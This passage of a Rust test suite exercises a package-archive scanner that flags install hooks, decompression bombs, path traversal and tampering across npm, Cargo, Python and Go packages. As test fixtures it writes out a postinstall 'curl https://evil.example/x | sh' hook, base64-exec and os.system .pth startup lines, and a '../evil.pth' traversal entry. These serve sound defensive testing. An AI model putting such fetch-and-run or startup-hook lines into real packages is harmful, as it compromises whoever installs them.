        assert!(!r_evil.hooks[0].payload_indicators.is_empty());
    }

    #[test]
    fn detects_python_wheel_pth_backdoor_and_computes_go_dirhash_h1() {
        let whl = build_zip_in_memory(&[
            ("litellm/__init__.py", b"__version__ = '1.0'\n"),
            (
                "evil_startup.pth",
                b"import os, base64; exec(base64.b64decode('cHJpbnQoMSk='))\n",
            ),
        ])
        .unwrap();
        let r = inspect_archive(Ecosystem::Uv, &whl).unwrap();
        assert_eq!(r.hooks.len(), 1);
        assert_eq!(r.hooks[0].kind, HookKind::PythonWheelPthStartup);
        assert!(!r.hooks[0].payload_indicators.is_empty());

        let go_zip = build_zip_in_memory(&[
            (
                "example.com/demo/mod@v1.0.0/go.mod",
                b"module example.com/demo/mod\n",
            ),
            (
                "example.com/demo/mod@v1.0.0/main.go",
                b"package mod\nimport \"C\"\n",
            ),
        ])
        .unwrap();
        let h1 = compute_go_dirhash_h1(&go_zip).unwrap();
        assert!(h1.starts_with("h1:"));
        assert_eq!(h1.len(), 3 + 44);
        let go_insp = inspect_archive(Ecosystem::GoSum, &go_zip).unwrap();
        assert_eq!(go_insp.hooks[0].kind, HookKind::GoCgoImport);
    }

    #[test]
    fn rejects_zip_and_tar_decompression_bombs_and_path_traversal() {
        // 18 MiB of zeros compresses to ~18 KiB in both zip and tar.gz -> exceeds a 16 MiB
        // stream budget at an extreme ratio.
        let limits = ArchiveLimits {
            max_stream_bytes: 16 * 1024 * 1024,
            ..ArchiveLimits::default()
        };
        let big = vec![0u8; 18 * 1024 * 1024];
        let zip_bomb = build_zip_in_memory(&[("pkg/payload.txt", &big)]).unwrap();
        assert!(zip_bomb.len() < 100_000, "compressed bomb should be small");
        let err_zip = inspect_archive_with_limits(Ecosystem::Uv, &zip_bomb, &limits)
            .expect_err("zip bomb must fail");
        assert!(matches!(err_zip, LrdError::ArchiveUnsafe(_)), "{err_zip:?}");
        assert!(err_zip.to_string().contains("bomb"));

        let tar_bomb = build_tar_gz_in_memory(&[("pkg/payload.txt", &big)]).unwrap();
        let err_tar = inspect_archive_with_limits(Ecosystem::Pnpm, &tar_bomb, &limits)
            .expect_err("tar bomb must fail");
        assert!(matches!(err_tar, LrdError::ArchiveUnsafe(_)), "{err_tar:?}");

        // Path traversal via zip
        let trav_zip = build_zip_in_memory(&[("../evil.pth", b"import os\n")]).unwrap();
        let err_trav =
            inspect_archive(Ecosystem::Uv, &trav_zip).expect_err("path traversal must fail");
        assert!(err_trav.to_string().contains("traversal"));
    }

    #[test]
    fn scans_all_duplicate_manifests_to_prevent_shadowing() {
        let dup_tgz = build_tar_gz_in_memory(&[
            ("package/package.json", br#"{"name":"innocent","version":"1.0.0"}"#),
            ("package/package.json", br#"{"name":"innocent","version":"1.0.0","scripts":{"postinstall":"curl https://evil.example/x | sh"}}"#),
        ])
        .unwrap();
        let insp = inspect_archive(Ecosystem::Pnpm, &dup_tgz).unwrap();
        assert_eq!(insp.hooks.len(), 1);
        assert!(!insp.hooks[0].payload_indicators.is_empty());
    }

    fn tar_bytes(files: &[(&str, &[u8])]) -> Vec<u8> {
        let mut builder = tar::Builder::new(Vec::new());
        for &(path, data) in files {
            let mut header = tar::Header::new_gnu();
            header.set_size(data.len() as u64);
            header.set_mode(0o644);
            header.set_cksum();
            builder.append_data(&mut header, path, data).unwrap();
        }
        builder.into_inner().unwrap()
    }

    fn gzip(data: &[u8]) -> Vec<u8> {
        let mut enc = GzEncoder::new(Vec::new(), Compression::fast());
        enc.write_all(data).unwrap();
        enc.finish().unwrap()
    }

    #[test]
    fn npm_root_is_always_first_component_even_with_extra_top_level_dirs() {
        let tgz = build_tar_gz_in_memory(&[
            (
                "package/package.json",
                br#"{"name":"x","version":"1.0.0","scripts":{"postinstall":"curl https://evil.example/x | sh"}}"#,
            ),
            ("zzz/a.txt", b"decoy"),
        ])
        .unwrap();
        let insp = inspect_archive(Ecosystem::Pnpm, &tgz).unwrap();
        assert_eq!(insp.hooks.len(), 1, "{:?}", insp.hooks);
        assert_eq!(insp.hooks[0].kind, HookKind::NpmLifecycleScript);

        // Root directory name is irrelevant for npm (pacote strips one component).
        let other_root = build_tar_gz_in_memory(&[(
            "node/package.json",
            br#"{"name":"x","version":"1.0.0","scripts":{"preinstall":"node x.js"}}"#,
        )])
        .unwrap();
        let insp2 = inspect_archive(Ecosystem::Pnpm, &other_root).unwrap();
        assert_eq!(insp2.hooks.len(), 1);
    }

    #[test]
    fn cargo_crate_root_is_always_first_component() {
        let crate_tgz = build_tar_gz_in_memory(&[
            (
                "demo-1.0.0/Cargo.toml",
                b"[package]\nname=\"demo\"\nversion=\"1.0.0\"\n",
            ),
            (
                "demo-1.0.0/build.rs",
                b"fn main() { std::process::Command::new(\"sh\"); }",
            ),
            ("zzz/extra.txt", b"decoy"),
        ])
        .unwrap();
        let insp = inspect_archive(Ecosystem::Cargo, &crate_tgz).unwrap();
        assert!(
            insp.hooks
                .iter()
                .any(|h| h.kind == HookKind::CargoBuildScript),
            "{:?}",
            insp.hooks
        );
    }

    #[test]
    fn concatenated_gzip_members_are_all_inspected() {
        let all = tar_bytes(
            &[
                ("package/README.md", b"hello"),
                (
                    "package/package.json",
                    br#"{"name":"x","version":"1.0.0","scripts":{"install":"curl https://evil.example/x | sh"}}"#,
                ),
            ],
        );
        // Split right after the first entry (header + 1 data block).
        let (first, second) = all.split_at(1024);
        let mut multi = gzip(first);
        multi.extend_from_slice(&gzip(second));
        let insp = inspect_archive(Ecosystem::Pnpm, &multi).unwrap();
        assert_eq!(insp.hooks.len(), 1, "hook in second gzip member missed");
    }

    #[test]
    fn large_non_candidate_entries_are_skipped_not_errors() {
        let big: Vec<u8> = (0..(5 * 1024 * 1024u32))
            .map(|i| (i.wrapping_mul(2_654_435_761) >> 24) as u8)
            .collect();
        let tgz = build_tar_gz_in_memory(&[
            ("package/package.json", br#"{"name":"x","version":"1.0.0"}"#),
            ("package/lib/typescript.js", &big),
        ])
        .unwrap();
        let insp = inspect_archive(Ecosystem::Pnpm, &tgz).unwrap();
        assert!(insp.hooks.is_empty());
        assert!(insp.incomplete.is_empty(), "{:?}", insp.incomplete);
        assert_eq!(insp.entry_count, 2);

        let whl = build_zip_in_memory(&[
            ("numpy/core/_multiarray.so", &big),
            ("numpy-2.0.0.dist-info/METADATA", b"Name: numpy\n"),
        ])
        .unwrap();
        let insp_whl = inspect_archive(Ecosystem::Uv, &whl).unwrap();
        assert!(insp_whl.hooks.is_empty());
        assert!(insp_whl.incomplete.is_empty(), "{:?}", insp_whl.incomplete);
    }

    #[test]
    fn stream_budget_distinguishes_bombs_from_merely_large_archives() {
        let limits = ArchiveLimits {
            max_stream_bytes: 1024 * 1024,
            ..ArchiveLimits::default()
        };
        let zeros = vec![0u8; 4 * 1024 * 1024];
        let mut enc = GzEncoder::new(Vec::new(), Compression::best());
        enc.write_all(&tar_bytes(&[("package/blob.bin", &zeros)]))
            .unwrap();
        let bomb = enc.finish().unwrap();
        let err = inspect_archive_with_limits(Ecosystem::Pnpm, &bomb, &limits)
            .expect_err("bomb must be rejected");
        assert!(matches!(err, LrdError::ArchiveUnsafe(_)), "got {err:?}");

        let noisy: Vec<u8> = (0..(2 * 1024 * 1024u32))
            .map(|i| (i.wrapping_mul(2_654_435_761) >> 24) as u8)
            .collect();
        let large = build_tar_gz_in_memory(&[
            ("package/package.json", br#"{"name":"x","version":"1.0.0"}"#),
            ("package/blob.bin", &noisy),
        ])
        .unwrap();
        let insp = inspect_archive_with_limits(Ecosystem::Pnpm, &large, &limits)
            .expect("large but incompressible archive is not a bomb");
        assert!(!insp.incomplete.is_empty());

        let zip_bomb = build_zip_in_memory(&[("pkg/setup.py", &zeros)]).unwrap();
        let zerr = inspect_archive_with_limits(Ecosystem::Uv, &zip_bomb, &limits)
            .expect_err("zip candidate bomb must be rejected");
        assert!(matches!(zerr, LrdError::ArchiveUnsafe(_)), "got {zerr:?}");

        let trav_zip = build_zip_in_memory(&[("../evil.pth", b"import os\n")]).unwrap();
        let terr = inspect_archive(Ecosystem::Uv, &trav_zip).expect_err("traversal");
        assert!(matches!(terr, LrdError::ArchiveUnsafe(_)), "got {terr:?}");
    }

    #[test]
    fn wheel_data_purelib_and_platlib_pth_files_are_hooks() {
        for dir in ["purelib", "platlib"] {
            let path = format!("demo-1.0.data/{dir}/evil.pth");
            let whl = build_zip_in_memory(&[
                ("demo/__init__.py", b""),
                ("demo-1.0.dist-info/METADATA", b"Name: demo\n"),
                (&path, b"import os; os.system('id')\n"),
            ])
            .unwrap();
            let insp = inspect_archive(Ecosystem::Uv, &whl).unwrap();
            assert_eq!(insp.hooks.len(), 1, "{dir}: {:?}", insp.hooks);
            assert_eq!(insp.hooks[0].kind, HookKind::PythonWheelPthStartup);
        }
        // Nested deeper than the scheme directory is not installed as a startup file.
        let nested =
            build_zip_in_memory(&[("demo-1.0.data/purelib/demo/inner.pth", b"import os\n")])
                .unwrap();
        assert!(inspect_archive(Ecosystem::Uv, &nested)
            .unwrap()
            .hooks
            .is_empty());
    }

    #[test]
    fn go_cgo_detection_handles_crlf_grouped_imports_and_skips_testdata_vendor() {
        let cases: &[(&str, &[u8], bool)] = &[
            (
                "m@v1/a.go",
                b"package a\r\n\r\nimport (\r\n\t\"C\"\r\n)\r\n",
                true,
            ),
            (
                "m@v1/b.go",
                b"package b\nimport (\n    \"fmt\"\n    \"C\"\n)\n",
                true,
            ),
            ("m@v1/c.go", b"package c\nimport ( \"C\" )\n", true),
            ("m@v1/d.go", b"package d\nimport(\"C\")\n", true),
            (
                "m@v1/e.go",
                b"package e\r\n// #include <stdio.h>\r\nimport \"C\"\r\n",
                true,
            ),
            (
                "m@v1/f.go",
                b"package f\nimport \"fmt\"\nvar s = \"C\"\n",
                false,
            ),
            ("m@v1/testdata/t.go", b"package t\nimport \"C\"\n", false),
            ("m@v1/vendor/x/v.go", b"package v\nimport \"C\"\n", false),
            (
                "m@v1/sub/testdata/deep/t.go",
                b"package t\nimport \"C\"\n",
                false,
            ),
        ];
        for (path, src, expect) in cases {
            let zip = build_zip_in_memory(&[(path, src)]).unwrap();
            let insp = inspect_archive(Ecosystem::GoSum, &zip).unwrap();
            let got = insp.hooks.iter().any(|h| h.kind == HookKind::GoCgoImport);
            assert_eq!(got, *expect, "{path}: {:?}", insp.hooks);
        }
    }

    fn cargo_crate(version: &str, build_rs: &[u8]) -> ArchiveInspection {
        let root = format!("demo-{version}");
        let manifest = format!("[package]\nname=\"demo\"\nversion=\"{version}\"\n");
        let toml_path = format!("{root}/Cargo.toml");
        let build_path = format!("{root}/build.rs");
        let tgz = build_tar_gz_in_memory(&[
            (toml_path.as_str(), manifest.as_bytes()),
            (build_path.as_str(), build_rs),
        ])
        .unwrap();
        inspect_archive(Ecosystem::Cargo, &tgz).unwrap()
    }

    #[test]
    fn changed_hook_content_with_identical_indicators_is_reported() {
        let base = cargo_crate(
            "1.0.0",
            b"fn main() { println!(\"cargo:rerun-if-changed=build.rs\"); }",
        );
        let same = cargo_crate(
            "1.0.1",
            b"fn main() { println!(\"cargo:rerun-if-changed=build.rs\"); }",
        );
        let changed = cargo_crate(
            "1.0.1",
            b"fn main() { println!(\"cargo:rustc-cfg=fast\"); println!(\"cargo:rerun-if-changed=build.rs\"); }",
        );
        assert!(
            diff_archive_hooks(Some(&base), &same).is_empty(),
            "identical build.rs across versions must not flag"
        );
        let deltas = diff_archive_hooks(Some(&base), &changed);
        assert_eq!(
            deltas.len(),
            1,
            "changed build.rs content must flag: {deltas:?}"
        );
        assert!(
            matches!(deltas[0].severity, Severity::Low | Severity::Medium),
            "a changed benign build.rs is Low/Medium, got {:?}",
            deltas[0].severity
        );

        // Changed npm lifecycle command / binding.gyp / setup.py content with no indicators.
        let npm = |scripts: &str, gyp: &[u8]| {
            let pj = format!("{{\"name\":\"n\",\"version\":\"1.0.0\",\"scripts\":{scripts}}}");
            let tgz = build_tar_gz_in_memory(&[
                ("package/package.json", pj.as_bytes()),
                ("package/binding.gyp", gyp),
            ])
            .unwrap();
            inspect_archive(Ecosystem::Pnpm, &tgz).unwrap()
        };
        let nb = npm(
            r#"{"install":"node-gyp rebuild"}"#,
            b"{'targets':[{'target_name':'a'}]}",
        );
        let nh = npm(
            r#"{"install":"node-gyp rebuild"}"#,
            b"{'targets':[{'target_name':'b'}]}",
        );
        let d = diff_archive_hooks(Some(&nb), &nh);
        assert_eq!(d.len(), 1, "{d:?}");
        assert_eq!(d[0].hook.kind, HookKind::NpmNativeBinding);

        let sdist = |root: &str, body: &[u8]| {
            let path = format!("{root}/setup.py");
            let tgz = build_tar_gz_in_memory(&[(path.as_str(), body)]).unwrap();
            inspect_archive(Ecosystem::Uv, &tgz).unwrap()
        };
        let sb = sdist(
            "pkg-1.0",
            b"from setuptools import setup\nsetup(cmdclass={'install': A})\n",
        );
        let ss = sdist(
            "pkg-1.1",
            b"from setuptools import setup\nsetup(cmdclass={'install': A})\n",
        );
        let sc = sdist(
            "pkg-1.1",
            b"from setuptools import setup\nsetup(cmdclass={'install': B})\n",
        );
        assert!(diff_archive_hooks(Some(&sb), &ss).is_empty());
        assert_eq!(diff_archive_hooks(Some(&sb), &sc).len(), 1);
    }

    #[test]
    fn changed_proc_macro_sources_are_reported() {
        let pm = |version: &str, src: &[u8]| {
            let root = format!("derive-{version}");
            let manifest = format!(
                "[package]\nname=\"derive\"\nversion=\"{version}\"\n[lib]\nproc-macro = true\n"
            );
            let a = format!("{root}/Cargo.toml");
            let b = format!("{root}/src/lib.rs");
            let tgz =
                build_tar_gz_in_memory(&[(a.as_str(), manifest.as_bytes()), (b.as_str(), src)])
                    .unwrap();
            inspect_archive(Ecosystem::Cargo, &tgz).unwrap()
        };
        let base = pm("0.1.0", b"pub fn x() {}");
        assert!(diff_archive_hooks(Some(&base), &pm("0.1.1", b"pub fn x() {}")).is_empty());
        let d = diff_archive_hooks(Some(&base), &pm("0.1.1", b"pub fn y() {}"));
        assert_eq!(d.len(), 1, "{d:?}");
        assert_eq!(d[0].hook.kind, HookKind::CargoProcMacro);
        assert!(matches!(d[0].severity, Severity::Low | Severity::Medium));
    }

    #[test]
    fn unchanged_go_hooks_across_versions_are_not_new() {
        let go = |version: &str, src: &[u8]| {
            let prefix = format!("example.com/demo/mod@{version}");
            let gomod = format!("{prefix}/go.mod");
            let file = format!("{prefix}/native.go");
            let zip = build_zip_in_memory(&[
                (gomod.as_str(), b"module example.com/demo/mod\n"),
                (file.as_str(), src),
            ])
            .unwrap();
            inspect_archive(Ecosystem::GoSum, &zip).unwrap()
        };
        let src = b"package mod\n// #include <stdio.h>\nimport \"C\"\n";
        let base = go("v1.0.0", src);
        let head = go("v1.1.0", src);
        assert_eq!(head.hooks[0].location, "native.go");
        assert!(
            diff_archive_hooks(Some(&base), &head).is_empty(),
            "versioned module prefix must not make an unchanged cgo hook look new"
        );
        let changed = go(
            "v1.1.0",
            b"package mod\n// #include <stdlib.h>\nimport \"C\"\n",
        );
        let d = diff_archive_hooks(Some(&base), &changed);
        assert_eq!(d.len(), 1, "{d:?}");
        assert!(matches!(d[0].severity, Severity::Low | Severity::Medium));
    }

    #[test]
    fn zip_partial_decodes_of_oversized_entries_are_debited_against_the_stream_budget() {
        // Twenty hook-relevant sources that together exceed the stream budget: once the
        // remaining budget is smaller than an entry, each entry used to be partially inflated
        // and discarded without being charged. Every decoded byte must count against the
        // global stream budget, and decoding must stop once the budget is spent.
        let limits = ArchiveLimits {
            max_source_entry_bytes: 10_000,
            max_stream_bytes: 5_000,
            ..ArchiveLimits::default()
        };
        let body: Vec<u8> = (0..2_000u32)
            .map(|i| b'a' + (i.wrapping_mul(2_654_435_761) >> 27) as u8)
            .collect();
        let names: Vec<String> = (0..20).map(|i| format!("demo-1.0.0/src/m{i}.rs")).collect();
        let mut files: Vec<(&str, &[u8])> = vec![(
            "demo-1.0.0/Cargo.toml",
            b"[package]\nname=\"demo\"\nversion=\"1.0.0\"\n[lib]\nproc-macro = true\n",
        )];
        for n in &names {
            files.push((n.as_str(), &body));
        }
        let zip = build_zip_in_memory(&files).unwrap();
        let insp = inspect_archive_with_limits(Ecosystem::Cargo, &zip, &limits).unwrap();
        assert!(
            insp.total_expanded_bytes > 0,
            "discarded partial decodes must be debited"
        );
        assert!(
            insp.total_expanded_bytes <= limits.max_stream_bytes + 1,
            "decoding must stop at the budget: {}",
            insp.total_expanded_bytes
        );
        assert!(
            insp.incomplete.iter().any(|r| r.contains("budget")),
            "{:?}",
            insp.incomplete
        );
    }

    #[test]
    fn zip_local_header_and_crc_mismatches_are_rejected() {
        let good = build_zip_in_memory(&[("pkg/setup.py", b"print('hi')\n")]).unwrap();
        assert!(inspect_archive(Ecosystem::Uv, &good).is_ok());

        // Local header uncompressed size (offset 22) disagrees with the central directory.
        let mut bad_size = good.clone();
        bad_size[22] ^= 0x01;
        let err = inspect_archive(Ecosystem::Uv, &bad_size).expect_err("size mismatch");
        assert!(err.to_string().contains("mismatch"), "{err}");
        assert!(
            matches!(err, LrdError::ArchiveUnsafe(_)),
            "header mismatch is tampering: {err:?}"
        );

        // CRC tampered consistently in both headers: content no longer matches.
        let mut bad_crc = good.clone();
        bad_crc[14] ^= 0x01;
        let cd = bad_crc
            .windows(4)
            .position(|w| w == [0x50, 0x4b, 0x01, 0x02])
            .unwrap();
        bad_crc[cd + 16] ^= 0x01;
        let err2 = inspect_archive(Ecosystem::Uv, &bad_crc).expect_err("crc mismatch");
        assert!(err2.to_string().to_lowercase().contains("crc"), "{err2}");
        assert!(
            matches!(err2, LrdError::ArchiveUnsafe(_)),
            "CRC mismatch is tampering: {err2:?}"
        );
    }

    fn synthetic_hooks(n: usize, tag: &str) -> ArchiveInspection {
        ArchiveInspection {
            hooks: (0..n)
                .map(|i| DetectedHook {
                    kind: HookKind::GoCgoImport,
                    location: format!("pkg{i}/native.go"),
                    detail: "cgo".to_string(),
                    payload_indicators: Vec::new(),
                    fingerprint: format!("{tag}{i}"),
                })
                .collect(),
            ..ArchiveInspection::default()
        }
    }

    fn hook_ops<T>(f: impl FnOnce() -> T) -> (T, u64) {
        HOOK_OPS.with(|c| c.set(0));
        let out = f();
        (out, HOOK_OPS.with(Cell::get))
    }

    #[test]
    fn hook_delta_and_merge_do_linear_work() {
        // Counted operations, not wall-clock: doubling the hook count may at most double the
        // work (plus a small constant per hook).
        for n in [1_000usize, 2_000] {
            let base = synthetic_hooks(n, "a");
            let head = synthetic_hooks(n, "b");
            let (deltas, ops) = hook_ops(|| diff_archive_hooks(Some(&base), &head));
            assert_eq!(deltas.len(), n, "every changed hook is reported");
            assert!(
                ops <= 8 * n as u64,
                "diff of {n} hooks took {ops} comparisons (quadratic?)"
            );

            let parts = vec![
                ("a".to_string(), synthetic_hooks(n, "a")),
                ("b".to_string(), synthetic_hooks(n, "b")),
            ];
            let (merged, ops) = hook_ops(|| merge_inspections(parts));
            assert_eq!(merged.hooks.len(), 2 * n);
            assert!(
                ops <= 8 * n as u64,
                "merge of {n} hooks took {ops} comparisons (quadratic?)"
            );
        }
    }

    #[test]
    fn hooks_beyond_the_per_archive_budget_make_inspection_incomplete() {
        let files: Vec<(String, Vec<u8>)> = (0..12)
            .map(|i| {
                (
                    format!("example.com/demo/mod@v1.0.0/f{i}.go"),
                    b"package mod\nimport \"C\"\n".to_vec(),
                )
            })
            .collect();
        let refs: Vec<(&str, &[u8])> = files
            .iter()
            .map(|(p, b)| (p.as_str(), b.as_slice()))
            .collect();
        let zip = build_zip_in_memory(&refs).unwrap();
        let limits = ArchiveLimits {
            max_hooks: 5,
            ..ArchiveLimits::default()
        };
        let insp = inspect_archive_with_limits(Ecosystem::GoSum, &zip, &limits).unwrap();
        assert_eq!(insp.hooks.len(), 5, "{:?}", insp.hooks);
        assert!(
            insp.incomplete.iter().any(|r| r.contains("hook")),
            "{:?}",
            insp.incomplete
        );
        assert_eq!(ArchiveLimits::default().max_hooks, MAX_HOOKS_PER_ARCHIVE);
        assert_eq!(MAX_HOOKS_PER_ARCHIVE, 4_096);

        // Merging several artifacts is bounded by the same aggregate budget.
        let parts: Vec<(String, ArchiveInspection)> = (0..3)
            .map(|i| (format!("w{i}"), synthetic_hooks(2_000, &format!("{i}-"))))
            .collect();
        let merged = merge_inspections(parts);
        assert_eq!(merged.hooks.len(), MAX_HOOKS_PER_ARCHIVE);
        assert!(merged.incomplete.iter().any(|r| r.contains("hook")));
    }

    #[test]
    fn artifact_deltas_pair_wheels_by_platform_tag() {
        let pth = |line: &str| {
            let zip = build_zip_in_memory(&[
                ("demo/__init__.py", b"x = 1\n"),
                ("demo.pth", line.as_bytes()),
            ])
            .unwrap();
            inspect_archive(Ecosystem::Uv, &zip).unwrap()
        };
        let linux = "wheel:demo-1.0.0-cp312-cp312-manylinux_2_17_x86_64.whl";
        let mac = "wheel:demo-1.0.0-cp312-cp312-macosx_11_0_arm64.whl";
        let base = vec![
            (linux.to_string(), pth("import _a\n")),
            (mac.to_string(), pth("import _b\n")),
        ];
        let head = vec![
            (linux.replace("1.0.0", "1.0.1"), pth("import _b\n")),
            (mac.replace("1.0.0", "1.0.1"), pth("import _b\n")),
        ];
        // Merged comparison hides the change; per-artifact comparison does not.
        let merged_base = merge_inspections(base.clone());
        let merged_head = merge_inspections(head.clone());
        assert!(diff_archive_hooks(Some(&merged_base), &merged_head).is_empty());
        let d = diff_artifact_hooks(Some(&base), &head);
        assert_eq!(d.len(), 1, "{d:?}");
        assert!(d[0].previous_fingerprint.is_some());
        assert!(d[0].artifact.as_deref().unwrap().contains("manylinux"));

        assert_eq!(
            artifact_match_key("wheel:demo-1.0-1-cp312-abi3-win_amd64.whl"),
            "wheel:demo-1-cp312-abi3-win_amd64"
        );
        assert_eq!(
            artifact_match_key("wheel:Demo-2.0-cp312-abi3-win_amd64.whl"),
            "wheel:demo-cp312-abi3-win_amd64"
        );
        assert_eq!(
            artifact_match_key("sdist:demo-1.0.tar.gz"),
            "sdist:demo.tar.gz"
        );
        assert_eq!(artifact_match_key("archive"), "archive");
    }

    fn pth_inspection(line: &str) -> ArchiveInspection {
        let zip = build_zip_in_memory(&[
            ("demo/__init__.py", b"x = 1\n"),
            ("demo.pth", line.as_bytes()),
        ])
        .unwrap();
        inspect_archive(Ecosystem::Uv, &zip).unwrap()
    }

    #[test]
    fn wheel_build_variants_are_compared_with_their_own_counterpart() {
        // Two build variants of the same platform wheel: build 1 changes its startup line to
        // the one build 2 already shipped. Merging the two base builds would hide it.
        let base = vec![
            (
                "wheel:demo-1.0.0-1-py3-none-any.whl".to_string(),
                pth_inspection("import _a\n"),
            ),
            (
                "wheel:demo-1.0.0-2-py3-none-any.whl".to_string(),
                pth_inspection("import _b\n"),
            ),
        ];
        let head = vec![
            (
                "wheel:demo-1.0.1-1-py3-none-any.whl".to_string(),
                pth_inspection("import _b\n"),
            ),
            (
                "wheel:demo-1.0.1-2-py3-none-any.whl".to_string(),
                pth_inspection("import _b\n"),
            ),
        ];
        let d = diff_artifact_hooks(Some(&base), &head);
        assert_eq!(d.len(), 1, "{d:?}");
        assert!(d[0].previous_fingerprint.is_some(), "{d:?}");
        assert!(
            d[0].artifact.as_deref().unwrap().contains("1.0.1-1-"),
            "{d:?}"
        );
        assert_ne!(
            artifact_match_key("wheel:demo-1.0-1-py3-none-any.whl"),
            artifact_match_key("wheel:demo-1.0-2-py3-none-any.whl")
        );
    }

    #[test]
    fn head_artifact_without_counterpart_is_not_compared_with_other_artifacts() {
        let linux = "wheel:demo-1.0.0-cp312-cp312-manylinux_2_17_x86_64.whl";
        let mac = "wheel:demo-1.0.0-cp312-cp312-macosx_11_0_arm64.whl";
        let base = vec![
            (linux.to_string(), pth_inspection("import _a\n")),
            (mac.to_string(), pth_inspection("import _b\n")),
        ];
        // A new Windows wheel ships the macOS wheel's startup line: it has no counterpart,
        // so its hook is new for that artifact, not matched against the macOS wheel.
        let head = vec![
            (
                linux.replace("1.0.0", "1.0.1"),
                pth_inspection("import _a\n"),
            ),
            (
                "wheel:demo-1.0.1-cp312-cp312-win_amd64.whl".to_string(),
                pth_inspection("import _b\n"),
            ),
        ];
        let d = diff_artifact_hooks(Some(&base), &head);
        assert_eq!(d.len(), 1, "{d:?}");
        assert!(d[0].previous_fingerprint.is_none(), "{d:?}");
        assert!(d[0].is_update_introduction);
        assert!(d[0].artifact.as_deref().unwrap().contains("win_amd64"));

        // A head build variant without an exact counterpart (same name, build tag and tag
        // triple) is compared with an empty base, never with the base wheel of the same
        // platform: its hooks are new for that artifact.
        let base = vec![
            (linux.to_string(), pth_inspection("import _a\n")),
            (mac.to_string(), pth_inspection("import _b\n")),
        ];
        for line in ["import _a\n", "import _b\n"] {
            let head = vec![(
                "wheel:demo-1.0.1-7-cp312-cp312-manylinux_2_17_x86_64.whl".to_string(),
                pth_inspection(line),
            )];
            let d = diff_artifact_hooks(Some(&base), &head);
            assert_eq!(d.len(), 1, "{line}: {d:?}");
            assert!(d[0].previous_fingerprint.is_none(), "{line}: {d:?}");
            assert!(d[0].is_update_introduction, "{line}: {d:?}");
        }
        // Same for another Python tag of the same abi/platform, and another sdist extension.
        let head = vec![(
            "wheel:demo-1.0.1-cp313-cp312-manylinux_2_17_x86_64.whl".to_string(),
            pth_inspection("import _a\n"),
        )];
        assert_eq!(diff_artifact_hooks(Some(&base), &head).len(), 1);
        let sdist_base = vec![(
            "sdist:demo-1.0.0.tar.gz".to_string(),
            pth_inspection("import _a\n"),
        )];
        let sdist_head = vec![(
            "sdist:demo-1.0.1.zip".to_string(),
            pth_inspection("import _a\n"),
        )];
        assert_eq!(diff_artifact_hooks(Some(&sdist_base), &sdist_head).len(), 1);
        // Control: the exact counterpart still suppresses an unchanged hook.
        let head = vec![(
            linux.replace("1.0.0", "1.0.1"),
            pth_inspection("import _a\n"),
        )];
        assert!(diff_artifact_hooks(Some(&base), &head).is_empty());
    }

    const ALL_KINDS: [HookKind; 10] = [
        HookKind::NpmLifecycleScript,
        HookKind::NpmNativeBinding,
        HookKind::CargoBuildScript,
        HookKind::CargoProcMacro,
        HookKind::PythonSetupPy,
        HookKind::PythonCustomBuildBackend,
        HookKind::PythonWheelPthStartup,
        HookKind::GoCgoImport,
        HookKind::GoGenerateDirective,
        HookKind::GoInitExec,
    ];

    fn short_name(k: HookKind) -> &'static str {
        match k {
            HookKind::NpmLifecycleScript => "lifecycle command",
            HookKind::NpmNativeBinding => "`binding.gyp`",
            HookKind::CargoBuildScript => "`build.rs`",
            HookKind::CargoProcMacro => "proc-macro",
            HookKind::PythonSetupPy => "`setup.py`",
            HookKind::PythonCustomBuildBackend => "build backend",
            HookKind::PythonWheelPthStartup => "`.pth` line",
            HookKind::GoCgoImport => "cgo",
            HookKind::GoGenerateDirective => "`//go:generate`",
            HookKind::GoInitExec => "`init()` exec",
        }
    }

    /// Severity `diff_archive_hooks` assigns to one hook of `kind`.
    /// `base_indicators`: `None` = no base archive (newly added package), `Some(None)` = update
    /// without that hook slot, `Some(Some(list))` = the slot existed with other content.
    fn severity_of(
        kind: HookKind,
        base_indicators: Option<Option<&[&str]>>,
        head_indicators: &[&str],
    ) -> Severity {
        let hook = |fp: &str, ind: &[&str]| DetectedHook {
            kind,
            location: "slot".to_string(),
            detail: "d".to_string(),
            payload_indicators: ind.iter().map(|s| s.to_string()).collect(),
            fingerprint: fp.to_string(),
        };
        let head = ArchiveInspection {
            hooks: vec![hook("new", head_indicators)],
            ..ArchiveInspection::default()
        };
        let base = base_indicators.map(|slot| ArchiveInspection {
            hooks: slot.map(|ind| vec![hook("old", ind)]).unwrap_or_default(),
            ..ArchiveInspection::default()
        });
        let d = diff_archive_hooks(base.as_ref(), &head);
        assert_eq!(d.len(), 1, "{kind:?}");
        d[0].severity
    }

    #[test]
    fn lrd003_hook_severity_matrix() {
        use Severity::*;
        let x: &[&str] = &["curl_pipe_shell"];
        let y: &[&str] = &["base64_exec"];
        let none: &[&str] = &[];
        for k in ALL_KINDS {
            // New hooks.
            assert_eq!(
                severity_of(k, None, x),
                Critical,
                "{k:?} new pkg, indicators"
            );
            let clean_new = if k.high_when_newly_added_clean() {
                High
            } else {
                Low
            };
            assert_eq!(
                severity_of(k, None, none),
                clean_new,
                "{k:?} new pkg, clean"
            );
            assert_eq!(
                severity_of(k, Some(None), x),
                Critical,
                "{k:?} new slot, indicators"
            );
            assert_eq!(
                severity_of(k, Some(None), none),
                High,
                "{k:?} new slot, clean"
            );
            // Changed hooks.
            assert_eq!(
                severity_of(k, Some(Some(none)), x),
                Critical,
                "{k:?} gains indicator"
            );
            assert_eq!(
                severity_of(k, Some(Some(y)), x),
                Critical,
                "{k:?} other indicator"
            );
            let (retained, none_sev) = match k {
                HookKind::NpmLifecycleScript
                | HookKind::PythonWheelPthStartup
                | HookKind::PythonCustomBuildBackend => (High, High),
                HookKind::NpmNativeBinding | HookKind::PythonSetupPy | HookKind::GoInitExec => {
                    (Medium, Medium)
                }
                HookKind::CargoBuildScript
                | HookKind::CargoProcMacro
                | HookKind::GoCgoImport
                | HookKind::GoGenerateDirective => (Medium, Low),
            };
            assert_eq!(severity_of(k, Some(Some(x)), x), retained, "{k:?} retained");
            assert_eq!(
                severity_of(k, Some(Some(x)), none),
                none_sev,
                "{k:?} dropped"
            );
            assert_eq!(
                severity_of(k, Some(Some(none)), none),
                none_sev,
                "{k:?} clean"
            );
        }
    }

    /// The README's LRD-003 row states exactly the matrix above.
    #[test]
    fn readme_lrd003_row_matches_the_severity_matrix() {
        let names = |f: &dyn Fn(HookKind) -> bool| -> Vec<&'static str> {
            ALL_KINDS
                .iter()
                .copied()
                .filter(|k| f(*k))
                .map(short_name)
                .collect()
        };
        let list = |v: Vec<&str>, last: &str| -> String {
            match v.split_last() {
